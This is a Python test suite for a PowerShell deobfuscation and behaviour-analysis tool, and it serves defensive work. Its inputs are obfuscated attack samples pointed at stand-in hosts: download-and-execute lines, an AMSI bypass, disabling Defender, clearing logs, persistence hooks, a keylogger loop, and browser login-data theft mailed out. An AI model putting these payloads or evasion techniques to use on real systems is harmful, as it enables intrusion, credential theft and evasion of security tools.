"""A PowerShell script as the input. Every input is written here and does nothing harmful."""

import base64
import gzip
import time
import unittest
import zlib

from unpack_python import _aes, _pad
from unpack_score import score_report
import unpack_source

HOME = "C:\\Users\\Alex"
TEMP = "%TEMP%"
# What most of the disguised inputs hide.
HIDDEN = "Write-Host inner; Invoke-WebRequest http://example.org/x"
# Write-Output three, encrypted by openssl with TripleDES, key 1 to 24 and IV 1 to 8.
TRIPLE = "608i9dr/HqwmITvaOdoRzS7FOgwfyhek"


def read(text, name="sample.ps1", seconds=20):
    data = text if isinstance(text, bytes) else text.encode()
    found = unpack_source.read(data, "powershell", name, seconds)
    assert not found.failed and found.ended != "crash", found.notes
    return found


def done(found, may=False):
    return [(item["action"], item["detail"]) for item in found.actions if item["may"] is may]


def every(found):
    return [(item["action"], item["detail"]) for item in found.actions]


def kinds(found):
    return {item["action"] for item in found.actions}


def said(found):
    return "\n".join(f"{action} {detail}" for action, detail in every(found))


def decoded(found):
    return "\n".join(item["data"].decode("utf-8", "replace") for item in found.layers)


def readable(found):
    return found.readable[1].decode() if found.readable else ""


def base(data):
    return base64.b64encode(data).decode()


def xored(text, key):
    return ",".join(str(byte ^ key) for byte in text.encode())


class Disguises(unittest.TestCase):
    def assert_hidden(self, code, expected="http://example.org/x"):
        found = read(code)
        self.assertIn(expected, decoded(found) + said(found), code)
        self.assertNotIn("unknown-code", kinds(found), code)
        return found

    def test_backticks_and_random_case(self):
        found = read("i`NVo`Ke-wEb`ReQ`uesT -uRi 'http://example.org/1' -OuTfIlE $env:TEMP\\1.bin")
        self.assertIn(("download", f"http://example.org/1 to {TEMP}\\1.bin"), done(found))
        self.assertIn("Invoke-WebRequest -Uri 'http://example.org/1' -OutFile $env:TEMP\\1.bin", readable(found))

    def test_format_strings_and_replace_chains(self):
        self.assert_hidden("&(\"{1}{0}\"-f 'x','ie') ((\"{2}{0}{1}\" -f 'wr ','http://example.org/x','i'))")
        self.assert_hidden("$a='Wri#te-Ho@st hi'.Replace('#','') -replace '@',''\niex $a", "Write-Host hi")

    def test_character_numbers(self):
        self.assert_hidden("iex ([char]87+[char](100+14)+'ite-Host c')", "Write-Host c")
        self.assert_hidden("iex (-join [char[]](105,119,114,32,120,46,99,111,109))", "x.com")

    def test_reversed_texts(self):
        self.assert_hidden("$s='tseT tsoH-etirW';iex (-join $s[-1..-($s.Length)])", "Write-Host Test")
        self.assert_hidden("$s=[char[]]'x gro.elpmaxe//:ptth rwi';[array]::Reverse($s);iex ($s -join '')", "http://example.org")
        self.assert_hidden("iex (-join [regex]::Matches('a tsoH-etirW','.','RightToLeft'))", "Write-Host a")

    def test_base64_and_hex(self):
        text = base(HIDDEN.encode("utf-16le"))
        self.assert_hidden(f"iex([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{text}')))")
        self.assert_hidden(f"$h='{HIDDEN.encode().hex()}'; iex (-join ($h -split '(..)' | ?{{$_}} | %{{[char][convert]::ToByte($_,16)}}))")
        self.assert_hidden(f"$h='{HIDDEN.encode().hex()}'\n"
                           f"$b=for($i=0;$i -lt $h.Length;$i+=2){{[Convert]::ToByte($h.Substring($i,2),16)}}\n"
                           "iex ([Text.Encoding]::ASCII.GetString($b))")

    def test_xor_loops(self):
        self.assert_hidden(f"$k=42; $d={xored(HIDDEN, 42)}; iex (-join ($d | ForEach-Object {{ [char]($_ -bxor $k) }}))")
        self.assert_hidden(f"$d=[byte[]]({xored(HIDDEN, 7)}); for($i=0;$i -lt $d.Length;$i++){{$d[$i]=$d[$i] -bxor 7}}\n"
                           "iex ([Text.Encoding]::UTF8.GetString($d))")

    def test_gzip_and_deflate(self):
        packed = base(gzip.compress(HIDDEN.encode()))
        self.assert_hidden(f"$ms=New-Object IO.MemoryStream(,[Convert]::FromBase64String('{packed}'))\n"
                           "$gz=New-Object IO.Compression.GzipStream($ms,[IO.Compression.CompressionMode]::Decompress)\n"
                           "$sr=New-Object IO.StreamReader($gz); iex $sr.ReadToEnd()")
        packed = base(zlib.compress(HIDDEN.encode())[2:-4])
        self.assert_hidden("iex (New-Object IO.StreamReader((New-Object IO.Compression.DeflateStream([IO.MemoryStream]"
                           f"[Convert]::FromBase64String('{packed}'),[IO.Compression.CompressionMode]::Decompress)),"
                           "[Text.Encoding]::ASCII)).ReadToEnd()")

    def test_encoded_command(self):
        found = read(f"powershell.exe -nop -w hidden -enc {base(HIDDEN.encode('utf-16le'))}")
        self.assertIn("http://example.org/x", decoded(found))
        self.assertIn(("request", "http://example.org/x"), every(found))

    def test_invoke_expression_from_letters_of_variables(self):
        for head in ("&($env:ComSpec[4,24,25]-join'')", ".($pshome[4]+$PSHOME[30]+'x')", ".($VerbosePreference.ToString()[1,3]+'x'-join'')",
                     "&((gv '*mdr*').Name[3,11,2]-join'')"):
            self.assert_hidden(f"{head} 'Write-Host letters'", "Write-Host letters")

    def test_invoke_expression_by_wildcard_and_alias(self):
        self.assert_hidden("&(gcm *ke-e*) 'Write-Host gcm'", "Write-Host gcm")
        self.assert_hidden(".(Get-Command i*e-E*n) 'Write-Host gcm2'", "Write-Host gcm2")
        self.assert_hidden("Set-Alias zz Invoke-Expression; zz 'iwr http://example.org/x'")
        self.assert_hidden("'Write-Host piped' | .(\"{1}{0}\"-f 'ex','i')", "Write-Host piped")

    def test_invoke_expression_through_the_engine(self):
        found = self.assert_hidden("$ExecutionContext.InvokeCommand.InvokeScript('Write-Host ic')\n"
                                   "$ExecutionContext.InvokeCommand.NewScriptBlock('Write-Host nb').Invoke()", "Write-Host nb")
        self.assertIn("Write-Host ic", decoded(found))
        self.assert_hidden("[scriptblock]::Create('Write-Host sbc').Invoke()", "Write-Host sbc")
        self.assert_hidden("& ([scriptblock]::Create('iwr http://example.org/x'))")

    def test_odd_variable_names(self):
        self.assert_hidden("${!@ #} = 'iwr http://example.org/x'; ${!@ #} | iex")

    def test_special_characters_only(self):
        digits = ("${=}", "${+}", "${@}", "${.}", "${[}", "${]}", "${(}", "${)}", "${&}", "${|}")
        body = "+".join('${"}' + "".join(digits[int(digit)] for digit in str(ord(char))) for char in "Write-Host sp")
        found = read('${;} = +$( ) ; ${=} = ${;} ; ${+} = ++${;} ; ${@} = ++${;} ; ${.} = ++${;} ; ${[} = ++${;} ; '
                     '${]} = ++${;} ; ${(} = ++${;} ; ${)} = ++${;} ; ${&} = ++${;} ; ${|} = ++${;}\n'
                     '${"} = "[" + "$(@{ })"[${)}] + "$(@{ })"["${+}${|}"] + "$(@{ })"["${@}${=}"] + "$?"[${+}] + "]"\n'
                     '${;} = "".("$(@{ })"["${+}${[}"] + "$(@{ })"["${+}${(}"] + "$(@{ })"[${=}] + "$(@{ })"[${[}] + '
                     '"$?"[${+}] + "$?"[${=}])\n'
                     '${;} = "$(@{ })"["${+}${[}"] + "$(@{ })"[${[}] + "${;}"["${@}${)}"]\n'
                     f'"{body} | ${{;}}" | &${{;}}\n')
        self.assertIn(b"Write-Host sp", [item["data"] for item in found.layers])

    def test_whitespace_encoding(self):
        hidden = "\t".join(" " * ord(char) for char in "Write-Output ws")
        self.assert_hidden(f"$s='{hidden}'\niex (-join($s.Split([char]9)|%{{[char]$_.Length}}))", "Write-Output ws")

    def test_aes(self):
        key, iv = bytes(range(32)), bytes(range(16))
        secret = base(_aes(key, "cbc", iv, _pad(b"iwr http://example.org/x"), True))
        self.assert_hidden(f"$a=New-Object Security.Cryptography.AesManaged; $a.Key=[byte[]](0..31); $a.IV=[byte[]](0..15)\n"
                           f"$c=[Convert]::FromBase64String('{secret}'); $d=$a.CreateDecryptor()\n"
                           "[Text.Encoding]::UTF8.GetString($d.TransformFinalBlock($c,0,$c.Length)) | iex")
        self.assert_hidden("$a=[Security.Cryptography.Aes]::Create(); $d=$a.CreateDecryptor([byte[]](0..31),[byte[]](0..15))\n"
                           f"$ms=New-Object IO.MemoryStream(,[Convert]::FromBase64String('{secret}'))\n"
                           "$cs=New-Object Security.Cryptography.CryptoStream($ms,$d,[Security.Cryptography.CryptoStreamMode]::Read)\n"
                           "$sr=New-Object IO.StreamReader $cs; $x=$sr.ReadToEnd(); iex $x")

    def test_triple_des(self):
        self.assert_hidden("$t=[Security.Cryptography.TripleDES]::Create(); $t.Key=[byte[]](1..24); $t.IV=[byte[]](1..8)\n"
                           f"$b=[Convert]::FromBase64String('{TRIPLE}'); $p=$t.CreateDecryptor().TransformFinalBlock($b,0,$b.Length)\n"
                           "iex ([Text.Encoding]::UTF8.GetString($p))", "Write-Output three")

    def test_secure_string_with_a_key(self):
        key, iv = bytes(range(32)), bytes(range(16))
        sealed = _aes(key, "cbc", iv, _pad("iwr http://example.org/x".encode("utf-16le")), True).hex()
        body = f"2|{base(iv)}|{sealed}"
        secret = "76492d1116743f0423413b16050a5345" + base(body.encode("utf-16le"))
        self.assert_hidden(f"$s='{secret}' | ConvertTo-SecureString -Key (0..31)\n"
                           "$b=[Runtime.InteropServices.Marshal]::SecureStringToBSTR($s)\n"
                           "iex ([Runtime.InteropServices.Marshal]::PtrToStringAuto($b))")
        self.assert_hidden(f"$s=ConvertTo-SecureString '{secret}' -Key (0..31)\n"
                           "$c=New-Object Management.Automation.PSCredential('x',$s); iex $c.GetNetworkCredential().Password")

    def test_a_key_from_outside_stays_unknown(self):
        found = read("$a=[Security.Cryptography.Aes]::Create(); $a.Key=[Convert]::FromBase64String($args[0])\n"
                     "$d=$a.CreateDecryptor(); iex ([Text.Encoding]::UTF8.GetString($d.TransformFinalBlock($c,0,16)))")
        self.assertNotIn("run", kinds(found))
        self.assertEqual(found.layers, [])


class Steps(unittest.TestCase):
    def test_code_from_the_web_keeps_its_address(self):
        for code in ("IEX (New-Object Net.WebClient).DownloadString('http://example.org/p.ps1')",
                     "iwr -useb http://example.org/p.ps1 | iex", "$r = irm http://example.org/p.ps1; Invoke-Expression $r"):
            found = read(code)
            self.assertIn("unknown-code", kinds(found), code)
            self.assertIn("http://example.org/p.ps1", " ".join(detail for action, detail in every(found) if action == "unknown-code"))

    def test_web_requests(self):
        found = read("Invoke-RestMethod -Uri http://example.org/api -Method Post -Body $data\n"
                     "$p=@{Uri='http://example.org/sp';OutFile='C:\\t\\sp.bin'}; iwr @p\n"
                     "Start-BitsTransfer -Source http://example.org/b -Destination C:\\t\\b.bin\n"
                     "$h=[System.Net.Http.HttpClient]::new(); $h.PostAsync('http://example.org/post', $body)\n"
                     "$w = New-Object System.Net.WebClient; $w.UploadFile('http://example.org/up', 'C:\\x\\a.zip')")
        for piece in ("example.org/api", "http://example.org/sp to C:\\t\\sp.bin", "http://example.org/b to C:\\t\\b.bin",
                      "example.org/post", "example.org/up"):
            self.assertIn(piece, said(found))

    def test_sockets(self):
        found = read("$c = New-Object System.Net.Sockets.TcpClient('example.org', 4444)\n"
                     "$l = [System.Net.Sockets.TcpListener]::new(8080); $l.Start()\n"
                     "$t=New-Object Net.Sockets.TCPClient; $t.Connect('192.0.2.1',443)")
        for piece in ("example.org", "4444", "8080", "192.0.2.1"):
            self.assertIn(piece, said(found))

    def test_tasks_services_and_startup(self):
        found = read("$a = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-File C:\\t\\x.ps1'\n"
                     "Register-ScheduledTask -TaskName Updater -Action $a -Trigger (New-ScheduledTaskTrigger -AtLogOn)\n"
                     "New-Service -Name svcx -BinaryPathName 'C:\\t\\x.exe' -StartupType Automatic\n"
                     "New-ItemProperty -Path HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run -Name u -Value C:\\t\\u.exe\n"
                     "Add-Content $PROFILE 'iwr http://example.org/pr'", "install.ps1")
        persist = " ".join(detail for action, detail in every(found) if action == "persist")
        for piece in ("Updater", "svcx", "C:\\t\\x.exe", "C:\\t\\u.exe", "profile"):
            self.assertIn(piece.casefold(), persist.casefold())

    def test_protection_and_logs(self):
        found = read("Set-MpPreference -DisableRealtimeMonitoring $true\n"
                     "[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils')"
                     ".GetField('amsiIn'+'itFailed','NonPublic,Static').SetValue($null,$true)\n"
                     "Clear-EventLog -LogName System\nSet-ExecutionPolicy Bypass -Scope CurrentUser -Force")
        self.assertIn("protection", kinds(found))
        self.assertIn("DisableRealtimeMonitoring", said(found))
        self.assertIn("Clear-EventLog", said(found))

    def test_wmi_subscription(self):
        found = read("$f=Set-WmiInstance -Namespace root\\subscription -Class __EventFilter -Arguments @{Name='Demo'}\n"
                     "Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd /c echo hi'")
        self.assertIn("persist", kinds(found))
        self.assertIn("echo hi", said(found))

    def test_native_code_and_keys(self):
        found = read("$src = @'\nusing System; using System.Runtime.InteropServices;\npublic class W {\n"
                     ' [DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr a, uint b, uint c, uint d);\n'
                     ' [DllImport("user32.dll")] public static extern short GetAsyncKeyState(int k);\n}\n\'@\n'
                     "Add-Type -TypeDefinition $src\n$p=[W]::VirtualAlloc(0,4096,0x3000,0x40)\n"
                     "while($true){ if([W]::GetAsyncKeyState(65)){ Add-Content $env:TEMP\\k.txt 'a' }; Start-Sleep 1 }")
        self.assertTrue({"native", "shellcode", "keys"} <= kinds(found), kinds(found))
        self.assertTrue(any(item["name"].endswith(".cs") for item in found.layers))

    def test_assembly_from_bytes(self):
        program = base(b"MZ" + bytes(62))
        found = read(f"$b=[Convert]::FromBase64String('{program}')\n[Reflection.Assembly]::Load($b).EntryPoint.Invoke($null,$null)")
        self.assertIn("assembly", kinds(found))
        self.assertTrue(any(item["data"].startswith(b"MZ") for item in found.layers))

    def test_screen_clipboard_archive_and_mail(self):
        found = read("$g=[Drawing.Graphics]::FromImage($bmp); $g.CopyFromScreen(0,0,0,0,$bmp.Size)\n$t=Get-Clipboard\n"
                     '$ck = "$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default\\Login Data"\nCopy-Item $ck C:\\t\\ld\n'
                     "Compress-Archive -Path C:\\t -DestinationPath C:\\t.zip\n"
                     "Send-MailMessage -To a@example.org -From b@example.org -Subject x -Attachments C:\\t.zip "
                     "-SmtpServer mail.example.org")
        for piece in ("Login Data", "C:\\t.zip", "mail.example.org"):
            self.assertIn(piece, said(found))
        self.assertTrue({"screen", "clipboard", "secrets"} <= kinds(found), kinds(found))

    def test_removing_itself(self):
        found = read("Remove-Item $MyInvocation.MyCommand.Path -Force", "clean.ps1")
        self.assertIn(("delete", "clean.ps1"), [(action, detail.rsplit("\\", 1)[-1]) for action, detail in done(found)])

    def test_other_languages_become_layers(self):
        found = read("cmd /c \"echo hi > %TEMP%\\z.txt\"\n"
                     "Start-Process powershell -ArgumentList '-nop','-c','iwr http://example.org/child'")
        self.assertIn("batch", {item["format"] for item in found.layers})
        self.assertIn("example.org/child", said(found))


class Flow(unittest.TestCase):
    def test_functions_blocks_jobs_and_pipelines(self):
        found = read("function Get-X { param($u) iwr $u }\nfunction Never { iwr http://example.org/never }\nGet-X http://example.org/fn\n"
                     "try { Get-Item x } catch { iwr http://example.org/catch }\n"
                     "switch($env:USERNAME){ 'a' { iwr http://example.org/switch } }\n"
                     "@('http://example.org/l1','http://example.org/l2') | ForEach-Object { Invoke-WebRequest $_ }\n"
                     "Start-Job -ScriptBlock { param($x) iwr $x } -ArgumentList http://example.org/job\n"
                     "class A { [void] Run() { iwr http://example.org/class } }\n"
                     "function P { begin { $a=1 } process { iwr http://example.org/process } end {} }\nP\n"
                     "1..2 | ForEach-Object -Parallel { iwr \"http://example.org/par$_\" } -ThrottleLimit 2")
        for name in ("fn", "catch", "switch", "l1", "l2", "job", "class", "process", "never", "par"):
            self.assertIn("example.org/" + name, said(found))
        self.assertIn("never", " ".join(detail for _, detail in done(found, may=True)))

    def test_splatting_and_here_strings(self):
        found = read("$h=@{FilePath='cmd.exe';ArgumentList='/c','echo 1';WindowStyle='Hidden'}\nStart-Process @h")
        self.assertIn("echo 1", said(found))
        found = read('$c = @"\niwr http://example.org/here\n"@\nInvoke-Command -ScriptBlock ([scriptblock]::Create($c))')
        self.assertIn("example.org/here", said(found))

    def test_endless_loops_end_and_say_so(self):
        for code in ("while($true){ Start-Sleep 1; $i++ }",
                     "for(;;){ try { iex (irm http://example.org/c2) } catch {}; Start-Sleep 60 }",
                     "do { $n++ } while ($true)\niwr http://example.org/after"):
            start = time.time()
            found = read(code, seconds=15)
            self.assertLess(time.time() - start, 15, code)
            self.assertIn("loop", " ".join(found.notes).casefold(), code)

    def test_long_loops_and_recursion_end(self):
        start = time.time()
        read("$i=0; while($i -lt 100000000){ $i++; $s += 'a' }; iwr http://example.org/big", seconds=15)
        read("function a{a}; a; $z='iex $z'; iex $z", seconds=15)
        self.assertLess(time.time() - start, 32)


class Ordinary(unittest.TestCase):
    def test_an_admin_script_stays_calm(self):
        found = read("""<#
.SYNOPSIS
  Rotates log files.
#>
[CmdletBinding()]
param([Parameter(Mandatory=$true)][string]$Path, [int]$Days = 30)
Set-StrictMode -Version Latest
function Write-Log { param([string]$Message) Add-Content -Path (Join-Path $Path 'rotate.log') -Value $Message }
if (-not (Test-Path $Path)) { throw "No such folder: $Path" }
$old = Get-ChildItem -Path $Path -Filter *.log | Where-Object { $_.LastWriteTime -lt (Get-Date).AddDays(-$Days) }
foreach ($file in $old) {
  try { Compress-Archive -Path $file.FullName -DestinationPath "$($file.FullName).zip"; Remove-Item $file.FullName; Write-Log "Rotated" }
  catch { Write-Log "Failed: $_" }
}
Get-Service -Name Spooler | Format-Table Name,Status
""", "rotate.ps1")
        self.assertLessEqual(kinds(found), {"write", "append", "delete", "archive"})
        self.assertEqual(found.layers, [])
        self.assertLess(score_report({**found.report("powershell"), "input": {"name": "rotate.ps1"}})["value"], 40)

    def test_a_module_uses_the_defaults_of_its_functions(self):
        found = read("""[CmdletBinding()]
param()
function Write-Log {
    param([Parameter(Mandatory)][string]$Message, [string]$Path = "$env:ProgramData\\App\\app.log")
    Add-Content -Path $Path -Value $Message
}
function Get-Age([datetime]$When) { (New-TimeSpan -Start $When -End (Get-Date)).Days }
Export-ModuleMember -Function Write-Log, Get-Age
""", "logging.psm1")
        self.assertEqual(every(found), [("append", "%PROGRAMDATA%\\App\\app.log")])

    def test_an_installer(self):
        found = read('#Requires -RunAsAdministrator\nparam([string]$Target = "$env:ProgramFiles\\App")\n'
                     "if (-not (Test-Path $Target)) { New-Item -ItemType Directory -Path $Target | Out-Null }\n"
                     'Copy-Item -Path "$PSScriptRoot\\files\\*" -Destination $Target -Recurse -Force\n'
                     'Write-Host "Installed to $Target"\n', "setup.ps1")
        self.assertLessEqual(kinds(found), {"write", "copy"})

    def test_the_readable_version_keeps_the_meaning(self):
        found = read("$a='QUJDREVGR0g='; iF($a){wRiTe-oUtPuT $a|%{$_}}\n$p = \"a`tb\"\n")
        text = readable(found)
        for piece in ("'QUJDREVGR0g='", "Write-Output", "ForEach-Object", '"a`tb"'):
            self.assertIn(piece, text)


if __name__ == "__main__":
    unittest.main()
